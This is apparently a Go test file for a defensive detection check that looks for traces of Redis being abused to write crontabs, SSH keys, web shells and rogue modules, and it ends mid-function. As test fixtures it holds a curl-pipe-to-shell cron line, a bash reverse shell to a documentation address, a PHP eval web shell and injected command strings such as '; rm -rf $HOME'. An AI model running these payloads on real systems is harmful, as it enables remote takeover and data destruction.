package redisabuse

import (
	"fmt"
	"net/netip"
	"os"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

func data(t *testing.T, name string) string {
	t.Helper()
	b, err := os.ReadFile("testdata/" + name)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

const passwd = "root:x:0:0:root:/root:/bin/bash\nredis:x:102:104::/var/lib/redis:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nalice:x:1000:1000::/home/alice:/bin/bash\n"

// cleanDump is a dump without any attack text, as Redis 7 writes it.
const cleanDump = "REDIS0011\xfa\x09redis-ver\x067.0.15\xfa\x0aredis-bits\xc0\x40\xfa\x05ctime\xc2\x8d\x9f\x28\x6b\xfe\x00\xfb\x01\x00\x00\x03foo\x03bar\xff\x24\x7f\xd4\x87\x29\x0d\xe1\x28"

// oldDump is the header of a dump written by Redis 6.2.
const oldDump = "REDIS0009\xfa\x09redis-ver\x066.2.14\xfa\x0aredis-bits\xc0\x40\xff"

// ordinary builds an ordinary system: accounts, a crontab, a key file, and
// the distribution's default Redis configuration with its data directory.
func ordinary(t *testing.T, confName string) *checktest.FS {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	fs.File("/etc/crontab", "SHELL=/bin/sh\n17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly\n", 0o644)
	fs.File("/etc/cron.d/e2scrub_all", "30 3 * * 0 root test -e /run/systemd/system || /sbin/e2scrub_all_cron\n", 0o644)
	// A job that mentions Redis is no dump.
	fs.File("/etc/cron.daily/redis-version", "#!/bin/sh\nredis-server --version | grep -o 'redis-version' || redis-cli info | grep redis-ver\n", 0o755)
	fs.File("/var/spool/cron/crontabs/alice", "*/5 * * * * /home/alice/bin/backup.sh\n", 0o600)
	fs.File("/root/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHsX0Yq8mXKc4cQm0yLQb0kS8v1Yv9m1Z3gkq1o7H0aB admin@laptop\n", 0o600)
	fs.File("/root/.bashrc", "# ~/.bashrc\nalias ll='ls -l'\n", 0o644)
	fs.File("/var/www/html/index.php", "<?php phpinfo(); ?>\n", 0o644)
	fs.File("/etc/redis/redis.conf", data(t, confName), 0o640)
	fs.File("/var/lib/redis/dump.rdb", cleanDump, 0o660)
	fs.File("/usr/lib/systemd/system/redis-server.service", "[Service]\nExecStart=/usr/bin/redis-server /etc/redis/redis.conf --supervised systemd --daemonize no\nUser=redis\n", 0o644)
	return fs
}

func TestOrdinaryServersReportNothing(t *testing.T) {
	for _, c := range []string{"debian12-redis.conf", "ubuntu2404-redis.conf", "rocky9-redis.conf", "alma9-redis.conf"} {
		t.Run(c, func(t *testing.T) {
			fs := ordinary(t, c)
			// The packaged server, started by systemd from its data directory.
			fs.Process(checktest.FakeProcess{PID: 1, Comm: "systemd", Cmdline: []string{"/sbin/init"}, Exe: "/usr/lib/systemd/systemd", MountNS: checktest.HostMountNS, Root: "/"})
			fs.Process(checktest.FakeProcess{PID: 700, PPID: 1, Comm: "redis-server", Cmdline: []string{"/usr/bin/redis-server 127.0.0.1:6379"}, Exe: "/usr/bin/redis-check-rdb", Cwd: "/var/lib/redis", UID: 102, Sockets: []uint64{9001}, MountNS: checktest.SandboxMountNS, Root: "/"})
			fs.ProcFile("700/maps", mapsOf("/usr/bin/redis-check-rdb", "/usr/lib/x86_64-linux-gnu/libssl.so.3 (deleted)", "/usr/lib/x86_64-linux-gnu/libc.so.6", "/usr/lib/x86_64-linux-gnu/libjemalloc.so.2"))
			fs.ProcFile("net/tcp", netFile(sock{"127.0.0.1:6379", 9001}))
			got := checktest.Run(t, Check{}, fs.Context())
			if len(got) != 0 {
				t.Errorf("want nothing on an ordinary server; got:\n%s", checktest.Dump(got))
			}
		})
	}
}

func TestNoRedisAtAll(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	fs.File("/etc/crontab", "17 * * * * root run-parts /etc/cron.hourly\n", 0o644)
	if got := checktest.Run(t, Check{}, fs.Context()); len(got) != 0 {
		t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
	}
	// An empty root must not fail either.
	if got := checktest.Run(t, Check{}, checktest.NewFS(t).Context()); len(got) != 0 {
		t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
	}
}

func TestDumpAsCrontab(t *testing.T) {
	for _, p := range []string{"/var/spool/cron/crontabs/root", "/var/spool/cron/root", "/var/spool/cron/tabs/root", "/etc/cron.d/root", "/etc/crontab"} {
		fs := ordinary(t, "debian12-redis.conf")
		fs.File(p, data(t, "attack.rdb"), 0o644)
		got := checktest.Run(t, Check{}, fs.Context())
		f := checktest.Want(t, got, check.Suspicious, "dump:"+p)
		if !strings.HasPrefix(f.Evidence["cron_line"], "*/2 * * * * curl -fsSL http://192.0.2.10/i.sh | sh") {
			t.Errorf("%s: cron line not shown: %q", p, f.Evidence)
		}
		if f.Evidence["header"] != "REDIS0010" || f.Evidence["redis_version"] != "7.0.15" {
			t.Errorf("%s: header or version missing: %q", p, f.Evidence)
		}
		// The cron check reports the same line: the text must tie the two together.
		if !strings.Contains(f.Reason, "A cron finding about this file is about that same line") {
			t.Errorf("%s: no pointer to the cron check's finding: %q", p, f.Reason)
		}
		if !strings.Contains(f.Evidence["ssh_key"], "ssh-ed25519 AAAAC3") {
			t.Errorf("%s: key not shown: %q", p, f.Evidence)
		}
		for _, s := range []string{f.Title, f.Reason, f.Verify, f.Evidence["cron_line"], f.Evidence["ssh_key"]} {
			if strings.ContainsAny(s, "\x00\n\xfa\xff\ufffd") {
				t.Errorf("%s: binary junk in %q", p, s)
			}
		}
		if len(got) != 1 {
			t.Errorf("%s: want exactly one finding; got:\n%s", p, checktest.Dump(got))
		}
	}
}

func TestDumpAsAuthorizedKeys(t *testing.T) {
	fs := ordinary(t, "debian12-redis.conf")
	fs.File("/root/.ssh/authorized_keys", data(t, "authorized_keys.rdb"), 0o600)
	// The service account Redis runs as has a home too.
	fs.File("/var/lib/redis/.ssh/authorized_keys2", data(t, "authorized_keys.rdb"), 0o600)
	// A temporary file Redis leaves behind when a save is interrupted.
	fs.File("/home/alice/.ssh/temp-4384.rdb", cleanDump, 0o600)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "dump:/root/.ssh/authorized_keys")
	if !strings.Contains(f.Evidence["ssh_key"], "attacker@kali") {
		t.Errorf("key not shown: %q", f.Evidence)
	}
	checktest.Want(t, got, check.Suspicious, "dump:/var/lib/redis/.ssh/authorized_keys2")
	checktest.Want(t, got, check.Suspicious, "dump:/home/alice/.ssh/temp-4384.rdb")
}

func TestDumpPartsInsideATextFile(t *testing.T) {
	// The header was cut off or text was put in front: the auxiliary
	// fields still give the dump away.
	fs := ordinary(t, "debian12-redis.conf")
	fs.File("/var/spool/cron/crontabs/root", "# m h dom mon dow command\n"+data(t, "attack.rdb")[9:], 0o600)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "dump:/var/spool/cron/crontabs/root")
}

func TestValkeyDump(t *testing.T) {
	fs := ordinary(t, "debian12-redis.conf")
	fs.File("/etc/cron.d/sys", "VALKEY080\xfa\x0avalkey-ver\x059.0.0\xfe\x00\x00\x01x\x1e\n* * * * * root /tmp/.x/run\n\n\xff", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "dump:/etc/cron.d/sys")
	if f.Evidence["redis_version"] != "9.0.0" || f.Evidence["cron_line"] == "" {
		t.Errorf("evidence: %q", f.Evidence)
	}
}

func TestDumpsElsewhere(t *testing.T) {
	fs := ordinary(t, "debian12-redis.conf")
	fs.File("/etc/passwd.rdb", cleanDump, 0o644)                 // a copy, named as what it is
	fs.File("/etc/sudoers.d/90-x", data(t, "attack.rdb"), 0o440) // read by sudo
	fs.File("/root/.bashrc", "REDIS0011\xfa\x09redis-ver\x067.0.15\xfe\x00\x00\x01x\x20\nbash -i >& /dev/tcp/192.0.2.10/4444 0>&1\n\xff", 0o644)
	fs.File("/root/dump.rdb", data(t, "attack.rdb"), 0o644)      // Redis run by hand from /root
	fs.File("/home/alice/redis-backup.rdb", cleanDump, 0o644)    // a backup copy
	fs.File("/var/lib/redis/root", data(t, "attack.rdb"), 0o644) // dbfilename changed, dir not yet
	fs.File("/var/www/html/shell.php", "REDIS0011\xfa\x09redis-ver\x067.0.15\xfe\x00\x00\x01x\x1e\n<?php @eval($_POST['c']); ?>\n\xff", 0o644)
	fs.File("/var/www/html/cache/dump.rdb", cleanDump, 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "dump:/etc/passwd.rdb")
	checktest.Want(t, got, check.Suspicious, "dump:/etc/sudoers.d/90-x")
	checktest.Want(t, got, check.Suspicious, "dump:/root/.bashrc")
	checktest.Want(t, got, check.Suspicious, "dump:/var/lib/redis/root")
	f := checktest.Want(t, got, check.Suspicious, "dump:/var/www/html/shell.php")
	if !strings.Contains(f.Evidence["code"], "<?php") {
		t.Errorf("code not shown: %q", f.Evidence)
	}
	for _, quiet := range []string{"/root/dump.rdb", "/home/alice/redis-backup.rdb", "/var/www/html/cache/dump.rdb", "/var/lib/redis/dump.rdb"} {
		checktest.NoneAbout(t, got, check.Info, quiet)
	}
}

func TestConfigTarget(t *testing.T) {
	base := data(t, "debian12-redis.conf")
	rewritten := "\n# Generated by CONFIG REWRITE\n"
	tests := []struct {
		name, extra string
		sev         check.Severity
		none        bool
		inTitle     string
	}{
		{"ssh", rewritten + "dir \"/root/.ssh\"\ndbfilename \"authorized_keys\"\n", check.Suspicious, false, "/root/.ssh/authorized_keys"},
		{"cron", "dir /var/spool/cron/\ndbfilename root\n", check.Suspicious, false, "a cron directory: /var/spool/cron/root"},
		{"cron.d default name", "DIR /etc/cron.d\n", check.Suspicious, false, "/etc/cron.d/dump.rdb"},
		{"service account ssh", "dir /var/lib/redis/.ssh\n", check.Suspicious, false, "an SSH key directory"},
		{"etc", "dir /etc\ndbfilename passwd\n", check.Suspicious, false, "/etc/passwd"},
		{"name only: crontab", "dbfilename root\n", check.Suspicious, false, "the name of a file that cron, sshd or a login reads: root"},
		{"name only: module", "dbfilename exp.so\n", check.Suspicious, false, "a program or script name (.so): exp.so"},
		{"web shell", "dir /var/www/html\ndbfilename shell.php\n", check.Suspicious, false, "a web directory: /var/www/html/shell.php"},
		{"web dir, default name", "dir /var/www/app\n", check.Review, false, "a web directory"},
		{"root home, default name", "dir /root\n", check.Review, false, "root's home directory"},
		{"own directory", "dir /srv/redis/data\ndbfilename app.rdb\n", 0, true, ""},
		{"relative dir", "dir ./\n", 0, true, ""},
		{"etc/redis is not /etc", "dir /etc/redis\n", 0, true, ""},
		{"commented out", "# dir /root/.ssh\n# dbfilename authorized_keys\n", 0, true, ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			fs := checktest.NewFS(t)
			fs.File("/etc/passwd", passwd, 0o644)
			fs.File("/etc/redis/redis.conf", base+tt.extra, 0o640)
			got := checktest.Run(t, Check{}, fs.Context())
			if tt.none {
				if len(got) != 0 {
					t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
				}
				return
			}
			f := checktest.Want(t, got, tt.sev, "conf-target:/etc/redis/redis.conf")
			if !strings.Contains(f.Title, tt.inTitle) {
				t.Errorf("title %q lacks %q", f.Title, tt.inTitle)
			}
			if tt.name == "ssh" && !strings.HasPrefix(f.Evidence["saved_by"], "CONFIG REWRITE") {
				t.Errorf("CONFIG REWRITE block not noticed: %q", f.Evidence)
			}
			if len(got) != 1 {
				t.Errorf("want one finding; got:\n%s", checktest.Dump(got))
			}
		})
	}
}

func TestConfigNeverShowsPassword(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/redis/redis.conf", "requirepass s3cr3t-pass\nmasterauth s3cr3t-pass\ndir /root/.ssh\ndbfilename authorized_keys\n", 0o640)
	for _, f := range checktest.Run(t, Check{}, fs.Context()) {
		if strings.Contains(fmt.Sprint(f), "s3cr3t") {
			t.Errorf("password leaked: %+v", f)
		}
	}
}

func TestConfigPlaces(t *testing.T) {
	// Other configuration locations, a unit's own file, and includes.
	fs := checktest.NewFS(t)
	fs.File("/etc/redis.conf", "dir /var/spool/cron\ndbfilename root\n", 0o640)
	fs.File("/etc/valkey/valkey.conf", "dir /etc/cron.d\n", 0o640)
	fs.File("/etc/keydb/keydb.conf", "dir /root/.ssh\n", 0o640)
	fs.File("/usr/local/etc/redis/6379.conf", "dir /home/alice/.ssh\n", 0o644)
	fs.File("/opt/cache/cache.conf", "dir /etc/profile.d\ndbfilename x.sh\n", 0o644)
	fs.File("/etc/systemd/system/cache.service", "[Service]\nExecStart=/usr/local/bin/redis-server /opt/cache/cache.conf\n", 0o644)
	fs.File("/etc/redis/redis.conf", "port 6379\ninclude /etc/redis/conf.d/*.conf\n", 0o640)
	fs.File("/etc/redis/conf.d/local.conf", "dir /var/lib/redis\ndbfilename authorized_keys\n", 0o640)
	// Another program's configuration is not read as Redis's.
	fs.File("/etc/systemd/system/web.service", "[Service]\nExecStart=/usr/sbin/nginx -c /etc/nginx/nginx.conf\n", 0o644)
	fs.File("/etc/nginx/nginx.conf", "dir /root/.ssh;\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	for _, p := range []string{"/etc/redis.conf", "/etc/valkey/valkey.conf", "/etc/keydb/keydb.conf", "/usr/local/etc/redis/6379.conf", "/opt/cache/cache.conf", "/etc/redis/redis.conf"} {
		checktest.Want(t, got, check.Suspicious, "conf-target:"+p)
	}
	if len(got) != 6 {
		t.Errorf("want 6 findings; got:\n%s", checktest.Dump(got))
	}
}

func TestConfigModules(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	fs.File("/tmp/exp.so", "\x7fELF....", 0o755)
	fs.File("/usr/lib/redis/modules/redisearch.so", "\x7fELF....", 0o755)
	fs.File("/opt/redis-stack/lib/rejson.so", "\x7fELF....", 0o755)
	fs.File("/var/lib/redis/exp.so", "\x7fELF....", 0o644)
	fs.File("/etc/redis/redis.conf", "dir /var/lib/redis\n"+
		"loadmodule /usr/lib/redis/modules/redisearch.so\n"+
		"loadmodule /opt/redis-stack/lib/rejson.so ARGS 1\n"+
		"loadmodule /tmp/exp.so\n"+
		"loadmodule /usr/lib/.cache/m.so\n"+
		"loadmodule ./exp.so\n", 0o640)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "conf-module:/etc/redis/redis.conf:/tmp/exp.so")
	if f.Evidence["package"] != "none" || f.Evidence["size"] == "" {
		t.Errorf("evidence: %q", f.Evidence)
	}
	f = checktest.Want(t, got, check.Suspicious, "conf-module:/etc/redis/redis.conf:/usr/lib/.cache/m.so")
	if !strings.HasPrefix(f.Evidence["exists"], "no") {
		t.Errorf("evidence: %q", f.Evidence)
	}
	checktest.Want(t, got, check.Review, "conf-module:/etc/redis/redis.conf:/var/lib/redis/exp.so")
	checktest.Want(t, got, check.Review, "data-elf:/var/lib/redis/exp.so")
	checktest.NoneAbout(t, got, check.Info, "redisearch.so")
	checktest.NoneAbout(t, got, check.Info, "rejson.so")
}

func TestDataDirectoryPrograms(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	// The dump was replaced by a library sent through replication.
	fs.File("/etc/redis/redis.conf", "dir /var/lib/redis\ndbfilename dump.rdb\n", 0o640)
	fs.File("/var/lib/redis/dump.rdb", "\x7fELF\x02\x01\x01", 0o644)
	// A directory that holds other software: only libraries count.
	fs.File("/etc/redis/app.conf", "port 6380\ndir /opt/app\n", 0o640)
	fs.File("/opt/app/app-server", "\x7fELF\x02\x01\x01", 0o755)
	fs.File("/opt/app/system.so", "\x7fELF\x02\x01\x01", 0o755)
	fs.File("/opt/app/notes.so", "not a program", 0o644)
	// A packaged file is left alone.
	fs.File("/var/lib/valkey/tool", "\x7fELF\x02\x01\x01", 0o755)
	fs.Owned("/var/lib/valkey/tool", "valkey", "")
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "data-elf:/var/lib/redis/dump.rdb")
	checktest.Want(t, got, check.Review, "data-elf:/opt/app/system.so")
	if len(got) != 2 {
		t.Errorf("want 2 findings; got:\n%s", checktest.Dump(got))
	}
}

// --- live -------------------------------------------------------------------

type sock struct {
	addr  string
	inode uint64
}

// netFile renders listening sockets the way /proc/net/tcp does.
func netFile(socks ...sock) string {
	var b strings.Builder
	b.WriteString("  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n")
	for i, s := range socks {
		a := netip.MustParseAddrPort(s.addr)
		raw := a.Addr().As4()
		fmt.Fprintf(&b, "%4d: %02X%02X%02X%02X:%04X 00000000:0000 0A 00000000:00000000 00:00000000 00000000   102        0 %d 1 0000000000000000 100 0 0 10 0\n",
			i, raw[3], raw[2], raw[1], raw[0], a.Port(), s.inode)
	}
	return b.String()
}

// mapsOf renders /proc/PID/maps with one executable mapping per path.
func mapsOf(paths ...string) string {
	var b strings.Builder
	for i, p := range paths {
		fmt.Fprintf(&b, "7f%02x00000000-7f%02x00001000 r--p 00000000 08:01 %d                    %s\n", i, i, 1000+i, p)
		fmt.Fprintf(&b, "7f%02x00001000-7f%02x00002000 r-xp 00001000 08:01 %d                    %s\n", i, i, 1000+i, p)
	}
	b.WriteString("7ffd00000000-7ffd00021000 rw-p 00000000 00:00 0                          [stack]\n7ffd00030000-7ffd00032000 r-xp 00000000 00:00 0                          [vdso]\n")
	return b.String()
}

func hostInit(fs *checktest.FS) {
	fs.Process(checktest.FakeProcess{PID: 1, Comm: "systemd", Cmdline: []string{"/sbin/init"}, Exe: "/usr/lib/systemd/systemd", MountNS: checktest.HostMountNS, Root: "/"})
}

func TestLiveWorkingDirectory(t *testing.T) {
	fs := ordinary(t, "debian12-redis.conf")
	hostInit(fs)
	fs.Process(checktest.FakeProcess{PID: 800, Comm: "redis-server", Cmdline: []string{"redis-server *:6379"}, Exe: "/usr/bin/redis-server", Cwd: "/var/spool/cron", MountNS: checktest.HostMountNS, Root: "/"})
	fs.Process(checktest.FakeProcess{PID: 801, Comm: "valkey-server", Cmdline: []string{"valkey-server 127.0.0.1:6380"}, Exe: "/usr/bin/valkey-server", Cwd: "/root/.ssh", MountNS: checktest.HostMountNS, Root: "/"})
	fs.Process(checktest.FakeProcess{PID: 802, Comm: "keydb-server", Cmdline: []string{"keydb-server 127.0.0.1:6381"}, Exe: "/usr/bin/keydb-server", Cwd: "/root", MountNS: checktest.HostMountNS, Root: "/"})
	fs.Process(checktest.FakeProcess{PID: 803, Comm: "redis-server", Cmdline: []string{"redis-server 127.0.0.1:6382"}, Exe: "/usr/bin/redis-server", Cwd: "/home/alice/project", UID: 1000, MountNS: checktest.HostMountNS, Root: "/"})
	// In containers: the image's start directory is no sign, a cron
	// directory still is.
	fs.Process(checktest.FakeProcess{PID: 900, Comm: "redis-server", Cmdline: []string{"redis-server *:6379"}, Exe: "/usr/local/bin/redis-server", Cwd: "/var/www/html", UID: 999, MountNS: checktest.ContainerMountNS, Root: checktest.ContainerRoot})
	fs.Process(checktest.FakeProcess{PID: 901, Comm: "redis-server", Cmdline: []string{"redis-server *:6379"}, Exe: "/usr/local/bin/redis-server", Cwd: "/etc/cron.d", MountNS: checktest.ContainerMountNS, Root: checktest.ContainerRoot})
	// Another program in a cron directory is not this check's business.
	fs.Process(checktest.FakeProcess{PID: 950, Comm: "cron", Cmdline: []string{"/usr/sbin/cron", "-f"}, Exe: "/usr/sbin/cron", Cwd: "/var/spool/cron", MountNS: checktest.HostMountNS, Root: "/"})
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "cwd:redis-server:/var/spool/cron")
	if f.PID != 800 || !strings.Contains(f.Title, "a cron directory") {
		t.Errorf("finding: %+v", f)
	}
	f = checktest.Want(t, got, check.Suspicious, "cwd:valkey-server:/root/.ssh")
	if !strings.HasPrefix(f.Title, "Valkey server") {
		t.Errorf("title: %q", f.Title)
	}
	checktest.Want(t, got, check.Review, "cwd:keydb-server:/root")
	f = checktest.Want(t, got, check.Suspicious, "cwd:redis-server:/etc/cron.d:container")
	if !strings.HasPrefix(f.Evidence["container"], "yes") {
		t.Errorf("container not marked: %q", f.Evidence)
	}
	if len(got) != 4 {
		t.Errorf("want 4 findings; got:\n%s", checktest.Dump(got))
	}
}

func TestLiveModules(t *testing.T) {
	fs := ordinary(t, "debian12-redis.conf")
	hostInit(fs)
	fs.File("/var/lib/redis/exp.so", "\x7fELF", 0o644)
	fs.Process(checktest.FakeProcess{PID: 800, Comm: "redis-server", Cmdline: []string{"/usr/bin/redis-server 127.0.0.1:6379"}, Exe: "/usr/bin/redis-server", Cwd: "/var/lib/redis", UID: os.Getuid(), MountNS: checktest.HostMountNS, Root: "/"})
	fs.ProcFile("800/maps", mapsOf("/usr/bin/redis-server", "/usr/lib/x86_64-linux-gnu/libc.so.6",
		"/usr/lib/x86_64-linux-gnu/libssl.so.3 (deleted)", "/opt/redis-stack/lib/rejson.so",
		"/tmp/exp.so (deleted)", "/dev/shm/x y.so", "/usr/lib/.sys/m.so", "/memfd:x (deleted)", "/var/lib/redis/exp.so", "/var/lib/redis/gone.so (deleted)"))
	// A container's server, judged by the paths /proc shows.
	fs.Process(checktest.FakeProcess{PID: 900, Comm: "redis-server", Cmdline: []string{"redis-server *:6379"}, Exe: "/usr/local/bin/redis-server", Cwd: "/data", UID: 999, MountNS: checktest.ContainerMountNS, Root: checktest.ContainerRoot})
	fs.ProcFile("900/maps", mapsOf("/usr/local/bin/redis-server", "/opt/redis-stack/lib/redisearch.so", "/tmp/m.so"))
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "module:redis-server:/tmp/exp.so")
	if f.Evidence["deleted"] != "yes" || f.PID != 800 {
		t.Errorf("finding: %+v", f)
	}
	checktest.Want(t, got, check.Suspicious, "module:redis-server:/dev/shm/x y.so")
	checktest.Want(t, got, check.Suspicious, "module:redis-server:/usr/lib/.sys/m.so")
	checktest.Want(t, got, check.Suspicious, "module:redis-server:/memfd:x")
	checktest.Want(t, got, check.Suspicious, "module:redis-server:/var/lib/redis/gone.so")
	checktest.Want(t, got, check.Suspicious, "module:redis-server:/tmp/m.so:container")
	// In the data directory: the server's own file is a strong sign (root
	// cannot be told apart from an administrator).
	want := check.Suspicious
	if os.Getuid() == 0 {
		want = check.Review
	}
	checktest.Want(t, got, want, "module:redis-server:/var/lib/redis/exp.so")
	for _, quiet := range []string{"libc.so", "libssl.so", "rejson.so", "redisearch.so", "module:redis-server:/usr/bin/redis-server"} {
		checktest.NoneAbout(t, got, check.Info, quiet)
	}
	if n := checktest.VerifyQuoted(t, got, "x y.so"); n == 0 {
		t.Error("no Verify command names the library with a space")
	}
}

func TestLiveOpenToTheNetwork(t *testing.T) {
	open := "bind 0.0.0.0\nprotected-mode no\nport 6379\ndir /var/lib/redis\n"
	tests := []struct {
		name, conf, listen, title string
		dump                      string
		want                      bool
	}{
		{"open", open, "0.0.0.0:6379", "redis-server *:6379", cleanDump, true},
		{"open on a private address", open, "10.0.0.5:6379", "redis-server 10.0.0.5:6379", cleanDump, true},
		{"loopback only", open, "127.0.0.1:6379", "redis-server 127.0.0.1:6379", cleanDump, false},
		{"password", open + "requirepass \"hunter2\"\n", "0.0.0.0:6379", "redis-server *:6379", cleanDump, false},
		{"empty password", open + "requirepass \"\"\n", "0.0.0.0:6379", "redis-server *:6379", cleanDump, true},
		{"acl file", open + "aclfile /etc/redis/users.acl\n", "0.0.0.0:6379", "redis-server *:6379", cleanDump, false},
		{"default user with password", open + "user default on >pw ~* +@all\n", "0.0.0.0:6379", "redis-server *:6379", cleanDump, false},
		{"default user nopass", open + "user default on nopass ~* &* +@all\n", "0.0.0.0:6379", "redis-server *:6379", cleanDump, true},
		{"protected mode, version 7", "bind 0.0.0.0\nprotected-mode yes\ndir /var/lib/redis\n", "0.0.0.0:6379", "redis-server *:6379", cleanDump, false},
		{"protected mode with bind, version 6", "bind 0.0.0.0\ndir /var/lib/redis\n", "0.0.0.0:6379", "redis-server *:6379", oldDump, true},
		{"protected mode without bind, version 6", "dir /var/lib/redis\n", "0.0.0.0:6379", "redis-server *:6379", oldDump, false},
		{"protected mode with bind, version unknown", "bind 0.0.0.0\ndir /var/lib/redis\n", "0.0.0.0:6379", "redis-server *:6379", "", false},
		{"another port's configuration", "port 7000\nbind 0.0.0.0\nprotected-mode no\n", "0.0.0.0:6379", "redis-server *:6379", cleanDump, false},
	}
	for _, tt := range tests {
		for _, root := range []bool{true, false} {
			t.Run(fmt.Sprintf("%s/sockets=%v", tt.name, root), func(t *testing.T) {
				fs := checktest.NewFS(t)
				fs.File("/etc/passwd", passwd, 0o644)
				fs.File("/etc/redis/redis.conf", tt.conf, 0o640)
				if tt.dump != "" {
					fs.File("/var/lib/redis/dump.rdb", tt.dump, 0o660)
				}
				hostInit(fs)
				p := checktest.FakeProcess{PID: 800, Comm: "redis-server", Cmdline: []string{tt.title}, Exe: "/usr/bin/redis-server", Cwd: "/var/lib/redis", UID: 102, MountNS: checktest.HostMountNS, Root: "/"}
				if root {
					// spoor as root sees which process holds the socket.
					p.Sockets = []uint64{9001}
				}
				fs.Process(p)
				fs.ProcFile("net/tcp", netFile(sock{tt.listen, 9001}))
				got := checktest.Run(t, Check{}, fs.Context())
				if !tt.want {
					if len(got) != 0 {
						t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
					}
					return
				}
				f := checktest.Want(t, got, check.Review, "open:redis-server:6379")
				if !strings.Contains(f.Reason, "misconfiguration, not a trace") || !strings.Contains(f.Evidence["listens_on"], ":6379") {
					t.Errorf("finding: %+v", f)
				}
				if strings.Contains(fmt.Sprint(f), "hunter2") {
					t.Errorf("password leaked: %+v", f)
				}
				if len(got) != 1 {
					t.Errorf("want one finding; got:\n%s", checktest.Dump(got))
				}
			})
		}
	}
}

func TestLiveOpenSkipsContainersAndSentinels(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/redis/redis.conf", "bind 0.0.0.0\nprotected-mode no\n", 0o640)
	fs.File("/etc/redis/sentinel.conf", "port 26379\nprotected-mode no\nsentinel monitor mymaster 10.0.0.5 6379 2\ndir /tmp\n", 0o640)
	hostInit(fs)
	// The host's configuration says nothing about a container's server.
	fs.Process(checktest.FakeProcess{PID: 900, Comm: "redis-server", Cmdline: []string{"redis-server *:6379"}, Exe: "/usr/local/bin/redis-server", Cwd: "/data", UID: 999, Sockets: []uint64{9001}, MountNS: checktest.ContainerMountNS, Root: checktest.ContainerRoot})
	fs.Process(checktest.FakeProcess{PID: 800, Comm: "redis-sentinel", Cmdline: []string{"/usr/bin/redis-sentinel *:26379 [sentinel]"}, Exe: "/usr/bin/redis-check-rdb", Cwd: "/tmp", UID: 102, Sockets: []uint64{9002}, MountNS: checktest.HostMountNS, Root: "/"})
	fs.ProcFile("net/tcp", netFile(sock{"0.0.0.0:6379", 9001}, sock{"0.0.0.0:26379", 9002}))
	if got := checktest.Run(t, Check{}, fs.Context()); len(got) != 0 {
		t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
	}
}

func TestHostilePathsAreQuotedAndCleaned(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	evil := "/etc/cron.d/x; rm -rf $HOME"
	fs.File(evil, data(t, "attack.rdb"), 0o644)
	fs.File("/etc/redis/a b.conf", "dir \"/root/.ssh/\\x1b[2Kx; id\"\ndbfilename \"authorized_keys\"\n", 0o640)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "dump:"+evil)
	f := checktest.Want(t, got, check.Suspicious, "conf-target:/etc/redis/a b.conf")
	if strings.Contains(f.Title+f.Verify+f.Reason, "\x1b") {
		t.Errorf("escape character kept: %q / %q", f.Title, f.Verify)
	}
	for _, v := range []string{"; rm -rf $HOME", "a b.conf", "x; id"} {
		if n := checktest.VerifyQuoted(t, got, v); n == 0 {
			t.Errorf("no Verify command mentions %q", v)
		}
	}
}

func TestParseConf(t *testing.T) {
	ds := parseConf("x.conf", []byte("# comment\r\n\n  DIR   \"/var/lib/my redis\"  \r\ndbfilename 'a\\'b'\nsave 900 1\nnotify-keyspace-events \"\"\nloadmodule /m.so \"a\\x41\\n\" b\n"))
	if len(ds) != 5 {
		t.Fatalf("directives: %+v", ds)
	}
	if ds[0].Name != "dir" || ds[0].Args[0] != "/var/lib/my redis" || ds[0].Line != 3 {
		t.Errorf("dir: %+v", ds[0])
	}
	if ds[1].Args[0] != "a'b" {
		t.Errorf("dbfilename: %+v", ds[1])
	}
	if len(ds[3].Args) != 1 || ds[3].Args[0] != "" {
		t.Errorf("empty argument: %+v", ds[3])
	}
	if got := ds[4].Args; len(got) != 3 || got[1] != "aA\n" {
		t.Errorf("loadmodule: %q", got)
	}
}

func TestSniffRDB(t *testing.T) {
	yes := []string{"REDIS0011", "REDIS0003\xfe\x00", "VALKEY080\xfa", "junk\xfa\x09redis-ver\x067.0.15", "x\xfa\x0aredis-bits\xc0\x40"}
	no := []string{"", "REDIS", "REDIS00", "redis0011", "# REDIS0011", "redis-ver 7.0.15", "grep redis-version", "redis-bits", "VALKEY", "SHELL=/bin/sh\n* * * * * root redis-cli ping\n"}
	for _, s := range yes {
		if _, ok := sniffRDB([]byte(s)); !ok {
			t.Errorf("%q not recognised", s)
		}
	}
	for _, s := range no {
